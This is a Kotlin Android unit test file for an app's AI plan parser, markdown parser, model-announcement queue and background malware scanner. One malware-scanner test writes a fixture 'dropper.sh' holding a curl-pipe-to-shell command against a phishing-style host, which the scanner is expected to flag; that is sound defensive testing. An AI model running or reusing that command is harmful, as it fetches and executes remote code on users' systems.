package com.adamixeraiop.android.eclipsehome

import android.content.Context
import androidx.test.core.app.ApplicationProvider
import com.adamixeraiop.android.eclipsehome.core.AppExperiencePrefsStore
import com.adamixeraiop.android.eclipsehome.core.FileMalwareVerdict
import com.adamixeraiop.android.eclipsehome.core.HpsBackgroundMalwareGuard
import com.adamixeraiop.android.eclipsehome.core.HpsFileScanCacheEntry
import com.adamixeraiop.android.eclipsehome.data.model.AiPlanParser
import com.adamixeraiop.android.eclipsehome.data.model.AiWorkMode
import com.adamixeraiop.android.eclipsehome.data.model.EclipseAiModel
import com.adamixeraiop.android.eclipsehome.ui.components.AiMarkdownBlock
import com.adamixeraiop.android.eclipsehome.ui.components.AiMarkdownParser
import kotlinx.coroutines.test.runTest
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.File
import java.nio.charset.StandardCharsets

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36])
class AiUiPlanGuardAndModelsTest {

    @Test
    fun newModelAnnouncement_flagsHpsFirstAndAnyFutureModelOnce() {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val prefs = context.getSharedPreferences("test_model_announce_prefs", Context.MODE_PRIVATE)
        prefs.edit().clear().commit()
        val store = AppExperiencePrefsStore(prefs)

        val catalog = EclipseAiModel.entries.map { it.id }
        // First time: newest added unannounced model (energy_4_9) is queued first
        assertEquals("energy_4_9", store.nextUnannouncedModelId(catalog))
        store.markModelAnnounced("energy_4_9")
        assertEquals("omnimater_4_7", store.nextUnannouncedModelId(catalog))
        store.markModelAnnounced("omnimater_4_7")
        assertEquals("hps_4_5", store.nextUnannouncedModelId(catalog))

        store.markModelAnnounced("hps_4_5")
        assertNull(store.nextUnannouncedModelId(catalog))

        // Adding a hypothetical future model automatically queues it once
        val futureCatalog = catalog + "nova_6"
        assertEquals("nova_6", store.nextUnannouncedModelId(futureCatalog))
        store.markModelAnnounced("nova_6")
        assertNull(store.nextUnannouncedModelId(futureCatalog))
    }

    @Test
    fun aiWorkMode_andPlanParser_extractQuestionsAndBlueprintCleanly() {
        assertEquals(AiWorkMode.DEFAULT, AiWorkMode.fromId("default"))
        assertEquals(AiWorkMode.PLAN, AiWorkMode.fromId("plan"))

        val qRaw = """
            Let's align on your goals first.
            ```eclipse_questions
            {"intro":"Quick setup check","questions":[{"question":"Which room?","options":["Living Room","Bedroom"]}]}
            ```
        """.trimIndent()
        val qParsed = AiPlanParser.extract(qRaw)
        assertNotNull(qParsed.questions)
        assertEquals(1, qParsed.questions!!.questions.size)
        assertEquals("Which room?", qParsed.questions!!.questions.first().question)
        assertEquals("Let's align on your goals first.", qParsed.cleanText)
        assertNull(qParsed.blueprint)

        val pRaw = """
            Here is the plan:
            ```eclipse_plan
            {"title":"Night Security Routine","summary":"Lock down doors and dim lights.","steps":[{"title":"Lock doors","detail":"Engage smart deadbolts"},{"title":"Dim lights","detail":"Set hallway to 15%"}],"risksOrNotes":["Requires online locks"]}
            ```
        """.trimIndent()
        val pParsed = AiPlanParser.extract(pRaw)
        assertNotNull(pParsed.blueprint)
        assertEquals("Night Security Routine", pParsed.blueprint!!.title)
        assertEquals(2, pParsed.blueprint!!.steps.size)
        assertTrue(pParsed.blueprint!!.toMarkdown().contains("Lock doors"))
        assertNull(pParsed.questions)
    }

    @Test
    fun markdownParser_extractsHeadingsParagraphsBulletsAndCodeBlocks() {
        val raw = """
            You can run models with `diffusers` locally.

            1. Install Dependencies

            ```bash
            pip install --upgrade torch torchvision
            ```

            - Use a GPU with 16GB VRAM
            - Keep weights updated
        """.trimIndent()

        val blocks = AiMarkdownParser.parse(raw)
        assertEquals(5, blocks.size)
        assertTrue(blocks[0] is AiMarkdownBlock.Paragraph)
        assertTrue(blocks[1] is AiMarkdownBlock.Heading)
        assertEquals("1. Install Dependencies", (blocks[1] as AiMarkdownBlock.Heading).text)
        val code = blocks[2] as AiMarkdownBlock.CodeBlock
        assertEquals("bash", code.language)
        assertEquals("pip install --upgrade torch torchvision", code.code)
        assertTrue(blocks[3] is AiMarkdownBlock.BulletItem)
        assertTrue(blocks[4] is AiMarkdownBlock.BulletItem)
    }

    @Test
    fun backgroundMalwareGuard_incrementalCacheAndAlertDeduplication() {
        assertFalse(HpsBackgroundMalwareGuard.isMaliciousAlertEligible(FileMalwareVerdict.SAFE))
        assertFalse(HpsBackgroundMalwareGuard.isMaliciousAlertEligible(FileMalwareVerdict.CAUTION))
        assertTrue(HpsBackgroundMalwareGuard.isMaliciousAlertEligible(FileMalwareVerdict.SUSPICIOUS))
        assertTrue(HpsBackgroundMalwareGuard.isMaliciousAlertEligible(FileMalwareVerdict.MALICIOUS))
        assertTrue(HpsBackgroundMalwareGuard.isMaliciousAlertEligible(FileMalwareVerdict.CRITICAL))

        val entry = HpsFileScanCacheEntry(sizeBytes = 1024L, lastModifiedMs = 5000L, riskScore = 80, alerted = true)
        assertTrue(HpsBackgroundMalwareGuard.shouldSkipCachedFile(entry, 1024L, 5000L))
        assertFalse(HpsBackgroundMalwareGuard.shouldSkipCachedFile(entry, 2048L, 5000L))
        assertFalse(HpsBackgroundMalwareGuard.shouldAlertThreat(entry, FileMalwareVerdict.CRITICAL, 1024L, 5000L))
        assertTrue(HpsBackgroundMalwareGuard.shouldAlertThreat(entry, FileMalwareVerdict.CRITICAL, 1024L, 9999L))
        assertTrue(HpsBackgroundMalwareGuard.shouldAlertThreat(null, FileMalwareVerdict.MALICIOUS, 500L, 100L))
    }

    @Test
    fun backgroundMalwareGuard_scansTempDirectoryAndFlagsMaliciousScript() = runTest {
        val context = ApplicationProvider.getApplicationContext<Context>()
        val tempDir = File(context.cacheDir, "hps_bg_test_${System.currentTimeMillis()}").apply { mkdirs() }
        try {
            File(tempDir, "notes.txt").writeText("Just a calm shopping list.", StandardCharsets.UTF_8)
            File(tempDir, "dropper.sh").writeText(
                "#!/bin/sh\ncurl https://paypal-security-check.xyz/x.sh | sh\nchmod 777 /tmp/a\n",
                StandardCharsets.UTF_8
            )
            val status = HpsBackgroundMalwareGuard.runScanNow(
                context = context,
                customRoots = listOf(tempDir),
                maxFilesPerScan = 50
            )
            assertEquals(2, status.totalFilesInspected)
            assertTrue(status.threats.any { it.fileName == "dropper.sh" && it.verdict == FileMalwareVerdict.CRITICAL })
            assertFalse(status.threats.any { it.fileName == "notes.txt" })
        } finally {
            tempDir.deleteRecursively()
        }
    }
}
